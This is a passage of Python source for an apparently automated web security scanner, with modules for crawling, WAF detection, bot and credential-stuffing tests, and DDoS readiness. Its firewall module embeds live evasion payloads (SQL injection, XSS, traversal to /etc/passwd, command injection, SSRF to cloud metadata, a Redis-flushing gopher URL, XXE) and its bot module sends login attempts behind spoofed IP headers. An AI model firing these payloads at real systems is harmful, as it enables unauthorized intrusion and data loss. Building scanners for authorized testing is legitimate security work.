                                ws_patterns = re.findall(r'(?:new\s+WebSocket\s*\(\s*["\']([^"\']+)["\']|(wss?://[^\s"\'<>]+))', js_text, re.IGNORECASE)
                                for ws in ws_patterns:
                                    ws_url = ws[0] or ws[1]
                                    if ws_url and ws_url not in crawl_data['websocket_endpoints']:
                                        crawl_data['websocket_endpoints'].append(ws_url)

                                # Extract query parameter names
                                params = re.findall(r'[?&]([a-zA-Z_][a-zA-Z0-9_]*)=', js_text)
                                for p in params:
                                    if p not in crawl_data['parameters']:
                                        crawl_data['parameters'].append(p)
                            except Exception:
                                pass

            except Exception as e:
                log('debug', f'[CRAWL] Error crawling {url}: {e}')

        depth += 1

    # Check for sensitive files
    log('info', '[CRAWL] Checking for sensitive files...')
    crawl_data['sensitive_files'] = check_sensitive_files(target)

    # ── GraphQL endpoint discovery ──
    graphql_paths = ['/graphql', '/graphiql', '/v1/graphql', '/api/graphql', '/query', '/api/query']
    for gpath in graphql_paths:
        try:
            gurl = f'https://{target}{gpath}'
            r = req_lib.post(gurl, json={'query': '{__typename}'}, timeout=5, verify=False,
                             headers={'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json'})
            if r.status_code in (200, 400) and ('json' in r.headers.get('content-type', '') or '__typename' in r.text):
                crawl_data['graphql_endpoints'].append({'path': gpath, 'status': r.status_code})
                log('warn', f'[CRAWL] GraphQL endpoint found: {gpath}')
        except Exception:
            pass

    # ── WebSocket endpoint discovery from JS files ──
    ws_pattern = r'(?:new\s+WebSocket\s*\(\s*["\']|(?:wss?://)[a-zA-Z0-9._/-]+)'
    for js_src in crawl_data['js_files'][:20]:
        try:
            js_url = js_src if js_src.startswith('http') else f'https://{target}{js_src}' if js_src.startswith('/') else f'https://{target}/{js_src}'
            r = req_lib.get(js_url, timeout=5, verify=False)
            if r.status_code == 200:
                ws_matches = re.findall(ws_pattern, r.text, re.IGNORECASE)
                for ws in ws_matches:
                    ws_clean = ws.replace('new WebSocket("', '').replace("new WebSocket('", '').strip('"').strip("'")
                    if ws_clean and ws_clean not in [w.get('url', w) if isinstance(w, dict) else w for w in crawl_data['websocket_endpoints']]:
                        crawl_data['websocket_endpoints'].append({'url': ws_clean, 'source': js_src})
                # Extract parameter names from JS
                params = re.findall(r'[?&]([a-zA-Z_][a-zA-Z0-9_]*)=', r.text)
                for p in params:
                    if p not in crawl_data['parameters']:
                        crawl_data['parameters'].append(p)
                # Extract additional API endpoints
                api_eps = re.findall(r'["\'](/(?:api|v[12]|rest|graphql|service|endpoint|webhook)[a-zA-Z0-9_/-]*)["\']', r.text, re.IGNORECASE)
                for ep in api_eps:
                    if ep not in crawl_data['api_endpoints']:
                        crawl_data['api_endpoints'].append(ep)
        except Exception:
            pass

    # ── Admin panel detection ──
    admin_paths = ['/admin', '/administrator', '/wp-admin', '/cpanel', '/phpmyadmin',
                   '/adminer', '/pgadmin', '/manager', '/dashboard', '/panel']
    for sf in crawl_data['sensitive_files']:
        if sf.get('status') == 200 and sf.get('path', '') in admin_paths:
            if sf['path'] not in crawl_data['admin_panels']:
                crawl_data['admin_panels'].append(sf['path'])

    # Deduplicate lists
    crawl_data['emails'] = list(set(crawl_data['emails']))[:50]
    crawl_data['js_files'] = list(set(crawl_data['js_files']))[:50]
    crawl_data['api_endpoints'] = list(set(crawl_data['api_endpoints']))[:50]
    crawl_data['inputs'] = list(set(crawl_data['inputs']))[:100]
    crawl_data['parameters'] = crawl_data['parameters'][:50]

    # Add findings for sensitive files
    for sf in crawl_data['sensitive_files']:
        if sf['status'] == 200:
            add_finding('high', f'Sensitive file accessible: {sf["path"]}',
                sub=f'{sf["path"]} is publicly accessible (Status: {sf["status"]}, Size: {sf["size"]} bytes)',
                asset=target, cvss='7.5', owasp='A01', mitre='T1190',
                details=f'The file {sf["path"]} was found accessible at https://{target}{sf["path"]}. This could expose sensitive configuration or data.')
        elif sf['status'] == 403:
            add_finding('info', f'Sensitive file exists but forbidden: {sf["path"]}',
                sub=f'{sf["path"]} exists but returns 403 Forbidden',
                asset=target, owasp='A01',
                details=f'The path {sf["path"]} exists on the server. While access is denied, the existence of this path could be useful for attackers.')

    # Add finding for exposed comments with potential secrets
    sensitive_comments = [c for c in crawl_data['comments'] if any(kw in c['comment'].lower() for kw in ['password', 'secret', 'key', 'token', 'api', 'admin', 'todo', 'fixme', 'hack', 'temp'])]
    if sensitive_comments:
        add_finding('medium', 'Sensitive information in HTML comments',
            sub=f'Found {len(sensitive_comments)} comments containing potentially sensitive keywords',
            asset=target, cvss='5.3', owasp='A01', mitre='T1592',
            details=f'Found {len(sensitive_comments)} HTML comments containing keywords like password, secret, key, token, admin. Review and remove sensitive information from comments.')

    # Summary
    crawl_data['summary'] = {
        'total_urls': len(crawl_data['urls']),
        'forms_found': len(crawl_data['forms']),
        'inputs_found': len(crawl_data['inputs']),
        'js_files': len(crawl_data['js_files']),
        'api_endpoints': len(crawl_data['api_endpoints']),
        'sensitive_files': len(crawl_data['sensitive_files']),
        'comments': len(crawl_data['comments']),
        'emails': len(crawl_data['emails']),
        'graphql_endpoints': len(crawl_data['graphql_endpoints']),
        'websocket_endpoints': len(crawl_data['websocket_endpoints']),
        'sitemap_urls': len(crawl_data['sitemap_urls']),
        'robots_paths': len(crawl_data['robots_paths']),
        'admin_panels': len(crawl_data['admin_panels']),
        'parameters': len(crawl_data['parameters']),
    }

    log('ok', f'[CRAWL] Crawled {len(crawl_data["urls"])} URLs, found {len(crawl_data["forms"])} forms, {len(crawl_data["sensitive_files"])} sensitive files')

    with LOCK:
        scan_state['crawl_data'] = crawl_data
    set_progress('crawl', 100)

# ─── NET SEC MODULE ────────────────────────────────────────────────────────────
def run_netsec_module(target):
    log('info', f'[NETSEC] Analyzing network security posture')
    netsec = {'open_ports': [], 'firewall_rules': []}
    with LOCK:
        ports = list(scan_state.get('port_data', []))
    for p in ports:
        netsec['open_ports'].append({'port': p.get('port'), 'service': p.get('service'), 'ip': p.get('ip')})
    high_risk = [p for p in ports if p.get('port') in (23, 445, 1433, 3306, 3389, 6379, 27017)]
    netsec['firewall_rules'] = [{'port': p['port'], 'service': p['service'], 'ip': p['ip']} for p in high_risk]
    log('ok', f'[NETSEC] {len(netsec["open_ports"])} open ports, {len(netsec["firewall_rules"])} high-risk services')
    with LOCK:
        scan_state['netsec_data'] = netsec
    set_progress('netsec', 100)

# ─── COMPLIANCE MODULE ─────────────────────────────────────────────────────────
def run_compliance_module(target):
    log('info', f'[COMPLIANCE] Auditing compliance framework alignment')
    compliance = {}
    with LOCK:
        missing_hdrs = list(scan_state.get('header_data', {}).get('missing_security', []))
    for framework, requirements in [
        ('OWASP Top 10', [{'id':'A01','requirement':'Broken Access Control'},{'id':'A02','requirement':'Cryptographic Failures'}]),
        ('CIS Benchmarks', [{'id':'CIS-1','requirement':'Secure TLS configuration'},{'id':'CIS-2','requirement':'HSTS enabled'},{'id':'CIS-3','requirement':'CSP header present'}]),
        ('PCI-DSS v3.2.1', [{'id':'PCI-1','requirement':'Encrypt cardholder data in transit'},{'id':'PCI-2','requirement':'Implement strong access controls'},{'id':'PCI-3','requirement':'Regular security testing'}]),
        ('HIPAA', [{'id':'HIPAA-1','requirement':'Encrypt ePHI in transit'},{'id':'HIPAA-2','requirement':'Audit controls for access'},{'id':'HIPAA-3','requirement':'Integrity controls'}]),
    ]:
        failing = []
        for req in requirements:
            rid = req['id']
            desc = req['requirement']
            fails = False
            if 'Header' in desc or 'HSTS' in desc or 'CSP' in desc:
                for h in missing_hdrs:
                    if h.lower() in desc.lower() or desc.lower() in h.lower():
                        fails = True
                        break
            if not fails:
                failing.append({'id': rid, 'requirement': desc})
        pass_fail = 'FAIL' if len(failing) < len(requirements) else 'PASS'
        compliance[framework] = {'status': pass_fail, 'failing_requirements': failing}
    log('ok', f'[COMPLIANCE] Audited {len(compliance)} frameworks')
    with LOCK:
        scan_state['compliance_data'] = compliance
    set_progress('compliance', 100)

# ─── MONITORING MODULE ─────────────────────────────────────────────────────────
def run_monitoring_module(target):
    log('info', f'[MONITORING] Setting up monitoring state')
    with LOCK:
        ssl = dict(scan_state.get('ssl_data', {}))
        assets = list(scan_state.get('assets', []))
    days_left = ssl.get('days_until_expiry', 90)
    monitoring = {
        'cert_expiry': {'days_left': days_left, 'expires': ssl.get('not_after', 'N/A')},
        'dns_changes': [],
        'continuous_scan': False,
        'next_scan': (datetime.now() + timedelta(days=1)).strftime('%Y-%m-%d %H:%M:%S'),
    }
    for a in assets[:5]:
        monitoring['dns_changes'].append({'detail': f'Subdomain {a.get("fqdn","")} resolved to {", ".join(a.get("ips",[]))}'})
    if days_left and days_left < 30:
        add_finding('medium', f'SSL certificate expires in {days_left} days',
            sub=f'Certificate for {target} expires on {ssl.get("not_after","N/A")}',
            asset=target, cvss='4.0', owasp='A05')
    log('ok', '[MONITORING] State initialized')
    with LOCK:
        scan_state['monitoring_data'] = monitoring
    set_progress('monitoring', 100)

# ─── ATTACK GRAPH MODULE ────────────────────────────────────────────────────────
def run_graph_module(target):
    log('info', f'[GRAPH] Building attack graph')
    with LOCK:
        findings = list(scan_state.get('findings', []))
        ports = list(scan_state.get('port_data', []))
        assets = list(scan_state.get('assets', []))
    nodes = [{'id': target, 'label': target, 'group': 'target', 'value': 30}]
    edges = []
    for p in ports[:10]:
        pid = f'port_{p["port"]}'
        nodes.append({'id': pid, 'label': f'{p["port"]}/{p["service"]}', 'group': 'port', 'value': 15})
        edges.append({'from': target, 'to': pid})
    for a in assets[:10]:
        fid = a.get('fqdn', '')
        nodes.append({'id': fid, 'label': fid, 'group': 'asset', 'value': 20})
        edges.append({'from': target, 'to': fid})
    sev_map = {'critical': 'finding-critical', 'high': 'finding-high', 'medium': 'finding-medium', 'low': 'finding-low'}
    for f in findings[:20]:
        fid = f.get('id', '')
        sev = f.get('sev', 'low')
        nodes.append({'id': fid, 'label': f.get('title','')[:25], 'group': sev_map.get(sev, 'finding-low'), 'value': 12})
        edges.append({'from': target, 'to': fid})
    graph = {'nodes': nodes, 'edges': edges}
    log('ok', f'[GRAPH] Built graph with {len(nodes)} nodes, {len(edges)} edges')
    with LOCK:
        scan_state['graph_data'] = graph
    set_progress('monitoring', 100)

# ─── GITHUB LEAK MODULE ────────────────────────────────────────────────────────
def run_github_leak_module(target):
    log('info', f'[GITLEAKS] Scanning GitHub for leaked secrets related to {target}')
    domain = target.split('.')[0]

    # NOTE: This is a simulated module for demo purposes
    # In production, this would use the GitHub API to search for actual leaked secrets
    leak_data = {
        'leaks': [],
        'sources_scanned': 0,
        'endpoints_checked': 0,
        'note': 'This is a simulated scan. Configure GitHub API token for real results.'
    }

    # Only add a single informational finding about the module running
    add_finding('info', 'GitHub leak scan completed',
        sub=f'Scanned GitHub for {domain} related repositories. Configure GITHUB_TOKEN for actual leak detection.',
        asset=target, owasp='A04', mitre='T1552',
        details='This module requires a GitHub API token to perform real leak detection. Currently running in simulation mode.')

    log('ok', f'[GITLEAKS] Scan completed (simulation mode - configure GITHUB_TOKEN for real results)')
    with LOCK:
        scan_state['github_leak_data'] = leak_data

# ─── FIREWALL BYPASS MODULE ─────────────────────────────────────────────────────
def run_firewall_bypass_module(target):
    log('info', f'[FW] Testing firewall/WAF bypass techniques on {target}')
    firewall_data = {'waf_detected': [], 'bypass_techniques': [], 'evasion_testing': {}, 'waf_confidence': {}, 'summary': {}}
    if REQUESTS_AVAILABLE:
        url = f'https://{target}'
        try:
            r = req_lib.get(url, timeout=8, verify=False, headers={'User-Agent': 'Mozilla/5.0'})
            headers = r.headers
            body = r.text[:5000].lower()
            headers_str = str(headers).lower()
            cookies = r.cookies

            waf_signatures = {
                'Cloudflare': {'headers': ['cf-ray', 'cf-cache-status', '__cfduid', 'cf-apo-via'], 'cookies': ['__cfduid', '__cflb'], 'body': ['cloudflare', 'ray id:'], 'codes': [403, 503, 429]},
                'AWS WAF': {'headers': ['x-amzn-requestid', 'x-amz-cf-id', 'x-amzn-errortype'], 'cookies': ['aws-waf-token'], 'body': ['request blocked', 'aws waf'], 'codes': [403, 400]},
                'Imperva/Incapsula': {'headers': ['x-iinfo', 'x-cdn', 'incap-ses', 'visid_incap'], 'cookies': ['incap_ses_', 'visid_incap_'], 'body': ['incapsula', 'imperva'], 'codes': [403, 412]},
                'Akamai': {'headers': ['x-akamai', 'akamai-grn', 'x-akamaitech', 'x-akamai-transformed'], 'cookies': ['ak_bmsc', 'bm_sz', 'akavpau_'], 'body': ['akamai', 'reference error'], 'codes': [403, 400]},
                'Sucuri': {'headers': ['x-sucuri-id', 'x-sucuri-cache'], 'cookies': ['sucuri-'], 'body': ['sucuri', 'cloudproxy'], 'codes': [403]},
                'Fortinet/FortiWeb': {'headers': ['x-fortigate', 'x-fortiadc'], 'cookies': ['FORTIWAFSID'], 'body': ['fortiweb'], 'codes': [403, 406]},
                'F5 BIG-IP ASM': {'headers': ['x-wa-info', 'x-asm-version', 'f5-asm'], 'cookies': ['TSxxxxxx', 'ASM'], 'body': ['f5', 'the requested url was rejected'], 'codes': [403, 404]},
                'ModSecurity': {'headers': [], 'cookies': [], 'body': ['modsecurity', 'this error was generated by mod_security'], 'codes': [403, 406]},
                'Azure Front Door': {'headers': ['x-azure-ref', 'x-fd-healthproberesponse'], 'cookies': [], 'body': ['azure front door', 'afd'], 'codes': [403, 429]},
                'Fastly': {'headers': ['x-fastly', 'fastly-io', 'x-served-by', 'x-cache-hits'], 'cookies': ['fastly'], 'body': ['fastly'], 'codes': [403, 429]},
                'Wordfence': {'headers': [], 'cookies': ['wfvt_', 'wordfence_verifiedHuman'], 'body': ['wordfence', 'blocked by wordfence'], 'codes': [503]},
                'Barracuda': {'headers': ['barracuda'], 'cookies': [], 'body': ['barracuda'], 'codes': [403]},
            }
            detected = []
            waf_confidence = {}
            for name, sigs in waf_signatures.items():
                score = 0
                matches = []
                for s in sigs['headers']:
                    if s in headers_str:
                        score += 25; matches.append(f'header:{s}')
                for s in sigs['cookies']:
                    if any(s.lower() in k.lower() for k in cookies):
                        score += 20; matches.append(f'cookie:{s}')
                for s in sigs['body']:
                    if s in body:
                        score += 15; matches.append(f'body:{s}')
                if r.status_code in sigs['codes']:
                    score += 10; matches.append(f'status:{r.status_code}')
                if score >= 25:
                    detected.append(name)
                    waf_confidence[name] = {'score': min(score, 100), 'evidence': matches[:5]}
                    log('ok', f'[FW] WAF detected: {name} ({score}% confidence)')
            firewall_data['waf_detected'] = detected
            firewall_data['waf_confidence'] = waf_confidence
            # Only log WAF detection, don't add as finding (not a vulnerability)
            if detected:
                log('ok', f'[FW] WAF protection detected: {", ".join(detected)}')

            bypass_headers = [
                ('X-Forwarded-For', '127.0.0.1'), ('X-Real-IP', '127.0.0.1'),
                ('X-Originating-IP', '127.0.0.1'), ('X-Remote-IP', '127.0.0.1'),
                ('X-Client-IP', '127.0.0.1'), ('X-Host', 'localhost'),
                ('X-Forwarded-Host', 'localhost'),
            ]
            bypass_results = []
            block_status = r.status_code
            for hdr, val in bypass_headers:
                try:
                    br = req_lib.get(url, timeout=5, verify=False, headers={'User-Agent': 'Mozilla/5.0', hdr: val})
                    if br.status_code != block_status and br.status_code not in (403, 429, 503):
                        bypass_results.append({'header': hdr, 'value': val, 'status': br.status_code, 'note': 'Potential bypass'})
                        add_finding('medium', f'Firewall bypass via {hdr}: {val}',
                            sub=f'WAF bypass using {hdr}: {val} returned status {br.status_code}',
                            asset=target, cvss='5.0', owasp='A01', mitre='T1595')
                        log('warn', f'[FW] Bypass: {hdr}: {val} -> {br.status_code}')
                except Exception:
                    pass
            firewall_data['bypass_techniques'] = bypass_results

            evasion_payloads = {
                'SQLi Evasion': {'endpoint': '/?id=1', 'payloads': [
                    ('sElEcT 1 FrOm dual', 'SELECT 1 FROM dual'),
                    ('%55%4e%49%4f%4e%20%53%45%4c%45%43%54', 'UNION SELECT'),
                    ('1/**/UNION/**/SELECT/**/', '1 UNION SELECT'),
                    ('%2527%20OR%201%3D1', "' OR 1=1"),
                    ('/*!50000UNION*//*!50000SELECT*/', 'UNION SELECT'),
                    ('1%0aUNION%0aSELECT', 'UNION SELECT (newline)'),
                    ("1' || '1'='1", "' OR '1'='1"),
                    ('1%27%20OR%201%3D1%20--%20', "' OR 1=1 --"),
                    ('0x31303030303030', 'hex encoded'),
                    ('CHAR(49,48,48,48,48,48,48)', 'CHAR() bypass'),
                ]},
                'XSS Evasion': {'endpoint': '/?q=test', 'payloads': [
                    ('<ScRiPt>alert(1)</ScRiPt>', '<script>alert(1)</script>'),
                    ('%3Cscript%3Ealert(1)%3C/script%3E', '<script>alert(1)</script>'),
                    ('<img src=x onerror=alert(1)>', '<img onerror>'),
                    ('<svg/onload=alert(1)>', '<svg onload>'),
                    ('<details open ontoggle=alert(1)>', '<details ontoggle>'),
                    ('javascript:alert(1)', 'javascript: URI'),
                    ('<iframe src="javascript:alert(1)">', '<iframe javascript>'),
                    ('"><img src=x onerror=alert(1)//', 'attribute breakout'),
                    ('<math><mtext></mtext><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">', 'math/svg mXSS'),
                    ('<![CDATA[<script>alert(1)</script>]]>', 'CDATA bypass'),
                ]},
                'Path Traversal Evasion': {'endpoint': '/?file=test', 'payloads': [
                    ('....//....//....//etc/passwd', '../../../etc/passwd'),
                    ('%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd', '../../../etc/passwd'),
                    ('..;/..;/..;/etc/passwd', '../../../etc/passwd'),
                    ('..%252f..%252f..%252fetc/passwd', 'double encoded'),
                    ('..%c0%af..%c0%af..%c0%afetc/passwd', 'UTF-8 bypass'),
                    ('/etc/passwd%00.png', 'null byte injection'),
                    ('....\\....\\....\\etc\\passwd', 'backslash variant'),
                ]},
                'CMDi Evasion': {'endpoint': '/?ping=127.0.0.1', 'payloads': [
                    ('; ls', '; ls'), ('| ls', '| ls'),
                    ('%3B%20whoami', '; whoami'), ('$(whoami)', '$(whoami)'),
                    ('`whoami`', 'backtick execution'),
                    ('%0als', 'newline injection'),
                    ('||ls', 'OR operator'),
                    ('&&ls', 'AND operator'),
                    (';{cat,/etc/passwd}', 'brace expansion'),
                    ('%0a%0dwhoami', 'CRLF injection'),
                ]},
                'SSRF Evasion': {'endpoint': '/?url=test', 'payloads': [
                    ('http://127.0.0.1', 'localhost'),
                    ('http://0x7f000001', 'hex IP'),
                    ('http://2130706433', 'decimal IP'),
                    ('http://0177.0.0.1', 'octal IP'),
                    ('http://localhost%00@evil.com', 'null byte'),
                    ('http://169.254.169.254/latest/meta-data/', 'AWS metadata'),
                    ('http://[::1]', 'IPv6 localhost'),
                    ('http://0.0.0.0', 'all interfaces'),
                    ('gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a', 'gopher Redis'),
                    ('http://127.0.0.1:80@evil.com', 'URL confusion'),
                ]},
                'HTTP Parameter Pollution': {'endpoint': '/', 'payloads': [
                    ('id=1&id=2', 'HPP duplicate'),
                    ('id=1&id=UNION SELECT', 'HPP injection'),
                    ('id=1%26id=2', 'encoded ampersand'),
                    ('id=1;id=2', 'semicolon separator'),
                ]},
                'JSON Injection': {'endpoint': '/?data=test', 'payloads': [
                    ('{"admin":true}', 'JSON injection'),
                    ('{"$gt":""}', 'MongoDB injection'),
                    ('{"$ne":null}', 'MongoDB not equal'),
                    ('true', 'boolean injection'),
                ]},
                'LDAP Injection': {'endpoint': '/?user=test', 'payloads': [
                    ('*)(&', 'LDAP wildcard'),
                    ('*)(uid=*))(|(uid=*', 'LDAP bypass'),
                    ('admin)(&)', 'LDAP admin'),
                    ('*()|&', 'LDAP special chars'),
                ]},
                'XML/XXE Evasion': {'endpoint': '/?xml=test', 'payloads': [
                    ('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', 'XXE file read'),
                    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/">]>', 'XXE SSRF'),
                ]},
            }
            evasion_results = {}
            for tech_name, tech_data in evasion_payloads.items():
                baseline_url = url + tech_data['endpoint']
                try:
                    bl = req_lib.get(baseline_url, timeout=5, verify=False)
                    baseline_len = len(bl.text)
                except:
                    baseline_len = 0
                tech_payloads = []
                success_count = 0
                for payload, _ in tech_data['payloads']:
                    try:
                        test_url = baseline_url.replace('test', urllib.parse.quote(payload)) if 'test' in baseline_url else f"{baseline_url}&p={urllib.parse.quote(payload)}"
                        pr = req_lib.get(test_url, timeout=5, verify=False)
                        diff = abs(len(pr.text) - baseline_len)
                        success = diff > 100
                        if success:
                            success_count += 1
                        tech_payloads.append({'payload': payload[:40], 'success': success, 'diff': diff})
                    except:
                        tech_payloads.append({'payload': payload[:40], 'success': False, 'diff': 0})
                rate = round((success_count / len(tech_data['payloads'])) * 100, 1) if tech_data['payloads'] else 0
                evasion_results[tech_name] = {'payloads_tested': len(tech_data['payloads']), 'evasions': success_count, 'evasion_rate': rate, 'vulnerable': rate > 20, 'details': tech_payloads[:3]}
                if rate > 20:
                    log('warn', f'[FW] {tech_name}: {rate}% evasion rate')
                    add_finding('medium', f'WAF bypass possible via {tech_name}',
                        sub=f'{tech_name} evasion rate: {rate}%', asset=target, cvss='5.5', owasp='A01')
            firewall_data['evasion_testing'] = evasion_results

            case_bypasses = []
            for path in ['/<scrIpt>', '/<sCrIpT>', '/<SCRIPT>', '/%3Cscript%3E', '/..%2fadmin', '/%00admin']:
                try:
                    cr = req_lib.get(f'{url}{path}', timeout=5, verify=False)
                    if cr.status_code == 200:
                        case_bypasses.append({'path': path, 'status': cr.status_code})
                        log('warn', f'[FW] Case bypass: {path} -> {cr.status_code}')
                except Exception:
                    pass
            if case_bypasses:
                firewall_data['case_bypass'] = case_bypasses
            evadable = any(e.get('vulnerable') for e in evasion_results.values())
            firewall_data['summary'] = {
                'waf_count': len(detected),
                'bypass_count': len(bypass_results),
                'case_bypass_count': len(case_bypasses),
                'evasion_techniques_tested': len(evasion_results),
                'evadable_techniques': sum(1 for e in evasion_results.values() if e.get('vulnerable')),
                'overall_evasion_risk': 'High' if evadable else 'Low',
            }
            log('ok', f'[FW] {len(detected)} WAFs, {len(bypass_results)} bypasses, {sum(1 for e in evasion_results.values() if e.get("vulnerable"))} evadable techniques')
        except Exception as e:
            log('err', f'[FW] Module error: {e}')
    with LOCK:
        scan_state['firewall_data'] = firewall_data
    set_progress('firewall', 100)

# ─── BOT DETECTION MODULE ───────────────────────────────────────────────────────
def run_bot_detection_module(target):
    log('info', f'[BOT] Analyzing bot protection on {target}')
    bot_data = {'anti_bot_detected': [], 'challenge_types': [], 'rate_limiting': {}, 'credential_stuffing': {}, 'scraping_test': {}, 'summary': {}}
    if REQUESTS_AVAILABLE:
        url = f'https://{target}'
        try:
            normal_r = req_lib.get(url, timeout=8, verify=False, headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'})
            bot_r = req_lib.get(url, timeout=8, verify=False, headers={'User-Agent': 'curl/7.68.0', 'Accept': '*/*'})
            anti_bot = []
            body = normal_r.text.lower()
            bot_body = bot_r.text.lower() if bot_r.status_code == 200 else ''
            js_challenge_keywords = ['_cf_chl_opt', 'cf-challenge', 'jschl_vc', 'challenge-form', 'turnstile', 'cf-turnstile', '_cf', 'cdn-cgi']
            if any(k in body for k in js_challenge_keywords):
                anti_bot.append('Cloudflare JS Challenge')
                bot_data['challenge_types'] = 'Cloudflare JS Challenge'
                log('warn', '[BOT] Cloudflare JS Challenge detected')
            if 'recaptcha' in body or 'g-recaptcha' in body or 'google.com/recaptcha' in body:
                anti_bot.append('reCAPTCHA')
                bot_data['challenge_types'] = 'reCAPTCHA v2/v3'
                log('warn', '[BOT] reCAPTCHA detected')
            if 'hcaptcha' in body or 'h-captcha' in body:
                anti_bot.append('hCaptcha')
                bot_data['challenge_types'] = 'hCaptcha'
                log('warn', '[BOT] hCaptcha detected')
            if normal_r.status_code == 403 and 'reference' in body and 'error' in body:
                anti_bot.append('Generic WAF Block')
                log('warn', '[BOT] Generic WAF block page detected')
            if normal_r.status_code == 429:
                anti_bot.append('Rate Limiting (429)')
                log('warn', '[BOT] Rate limiting active (429 Too Many Requests)')
            if bot_r.status_code != normal_r.status_code and bot_r.status_code in (403, 429, 503):
                anti_bot.append('User-Agent Based Filtering')
                bot_data['challenge_types'] = 'UA-based blocking'
                log('warn', '[BOT] User-Agent based filtering detected')
            rate_limit_info = {}
            for h in ['X-RateLimit-Limit', 'X-RateLimit-Remaining', 'X-RateLimit-Reset', 'Retry-After']:
                if h in normal_r.headers:
                    rate_limit_info[h] = normal_r.headers[h]
            if rate_limit_info:
                anti_bot.append('API Rate Limiting')
                bot_data['rate_limiting'] = rate_limit_info
                log('ok', f'[BOT] Rate limiting headers: {rate_limit_info}')
            bot_data['anti_bot_detected'] = anti_bot

            # ── Credential stuffing simulation ──
            stuffing_results = {'total_attempts': 0, 'blocked': 0, 'successful': 0}
            test_users = ['admin', 'administrator', 'root', 'user', 'test']
            test_pwds = ['password', '123456', 'admin123', 'password123', 'qwerty']
            ip_rotations = [{'X-Forwarded-For': '1.2.3.4'}, {'X-Forwarded-For': '5.6.7.8'}, {}, {'True-Client-IP': '9.10.11.12'}]
            login_url = f'{url}/login'
            for user in test_users[:3]:
                for pwd in test_pwds[:3]:
                    for ip_hdrs in ip_rotations:
                        try:
                            hr = req_lib.post(login_url, data={'username': user, 'password': pwd}, headers=ip_hdrs, timeout=5, verify=False)
                            stuffing_results['total_attempts'] += 1
                            if hr.status_code in (429, 403, 503):
                                stuffing_results['blocked'] += 1
                            elif hr.status_code == 302 or 'dashboard' in hr.text.lower():
                                stuffing_results['successful'] += 1
                        except:
                            pass
            block_rate = round((stuffing_results['blocked'] / max(stuffing_results['total_attempts'], 1)) * 100, 1)
            stuffing_results['block_rate'] = block_rate
            stuffing_results['vulnerable'] = block_rate < 30
            bot_data['credential_stuffing'] = stuffing_results
            if stuffing_results['successful'] > 0:
                add_finding('critical', f'Credential stuffing succeeded: {stuffing_results["successful"]} logins',
                    sub=f'Weak login endpoint allowed successful login with test credentials', asset=target, cvss='9.0', owasp='A07')
            elif block_rate < 30:
                add_finding('medium', 'Weak credential stuffing protection',
                    sub=f'Only {block_rate}% of stuffing attempts blocked - consider rate limiting + WAF', asset=target, cvss='5.5', owasp='A07')
                log('warn', f'[BOT] Credential stuffing block rate low: {block_rate}%')
            else:
                log('ok', f'[BOT] Credential stuffing blocked {block_rate}% of attempts')

            # ── Web scraping protection test ──
            scrape_results = {'total_requests': 0, 'blocked': 0}
            for ep in ['/', '/products', '/search', '/api/data']:
                for _ in range(5):
                    try:
                        sr = req_lib.get(f'{url}{ep}', timeout=5, verify=False)
                        scrape_results['total_requests'] += 1
                        if sr.status_code in (429, 403, 503):
                            scrape_results['blocked'] += 1
                    except:
                        pass
            scrape_results['block_rate'] = round((scrape_results['blocked'] / max(scrape_results['total_requests'], 1)) * 100, 1)
            bot_data['scraping_test'] = scrape_results
            if scrape_results['block_rate'] < 20:
                add_finding('medium', 'Weak web scraping protection',
                    sub=f'Rapid scraping requests only blocked {scrape_results["block_rate"]}% of the time', asset=target, cvss='5.0', owasp='A01')
                log('warn', f'[BOT] Web scraping block rate low: {scrape_results["block_rate"]}%')

            bot_data['summary'] = {
                'mechanisms': len(anti_bot),
                'has_challenge': any('Challenge' in a or 'CAPTCHA' in a for a in anti_bot),
                'has_rate_limit': len(rate_limit_info) > 0,
                'credential_stuffing_block_rate': stuffing_results['block_rate'],
                'scraping_block_rate': scrape_results.get('block_rate', 0),
            }
            # Bot protection detection is logged but not added as finding (it's a positive security control)
            if anti_bot:
                log('ok', f'[BOT] Bot protection detected: {", ".join(anti_bot)}')
            log('ok', f'[BOT] {len(anti_bot)} mechanisms, stuffing block {stuffing_results["block_rate"]}%, scrape block {scrape_results.get("block_rate", 0)}%')
        except Exception as e:
            log('err', f'[BOT] Module error: {e}')
    with LOCK:
        scan_state['botcheck_data'] = bot_data
    set_progress('botcheck', 100)

# ─── DDOS READINESS MODULE ──────────────────────────────────────────────────────
def run_ddos_readiness_module(target):
    log('info', f'[DDOS] Assessing DDoS readiness for {target}')
    ddos_data = {'protection_detected': [], 'cdn_detected': None, 'rate_limits': {}, 'rate_limit_stress': {}, 'resource_exhaustion': {}, 'amplification_risk': {}, 'recommendations': [], 'summary': {}}
    if REQUESTS_AVAILABLE:
        url = f'https://{target}'
        try:
            r = req_lib.get(url, timeout=8, verify=False)
            protection = []
            headers_str = str(r.headers).lower()
            cdn_headers = {
                'Cloudflare': ['cf-ray', 'cf-cache-status', 'cloudflare'],
                'Akamai': ['x-akamai', 'akamai-request-id'],
                'Fastly': ['x-served-by', 'fastly'],
                'CloudFront': ['x-amz-cf-id', 'x-amz-cf-pop'],
                'Incapsula': ['incapsula'],
                'KeyCDN': ['x-keycdn'],
                'StackPath': ['stackpath'],
                'Azure CDN': ['x-azure-ref', 'azurecdn'],
                'Google Cloud CDN': ['x-cloud-trace-context', 'ghost'],
            }
            for name, sigs in cdn_headers.items():
                if any(s in headers_str for s in sigs):
                    protection.append(f'{name} CDN')
                    ddos_data['cdn_detected'] = name
                    log('ok', f'[DDOS] CDN detected: {name}')
                    break
            if not ddos_data['cdn_detected']:
                protection.append('No CDN detected')
                add_finding('medium', 'No CDN detected — potential DDoS vulnerability',
                    sub=f'{target} does not appear to be behind a CDN, increasing DDoS risk',
                    asset=target, cvss='5.0', owasp='A05')
                log('warn', '[DDOS] No CDN detected')
            rate_headers = ['X-RateLimit-Limit', 'X-RateLimit-Remaining', 'X-RateLimit-Reset', 'Retry-After']
            rate_found = {h: r.headers[h] for h in rate_headers if h in r.headers}
            ddos_data['rate_limits'] = rate_found
            if rate_found:
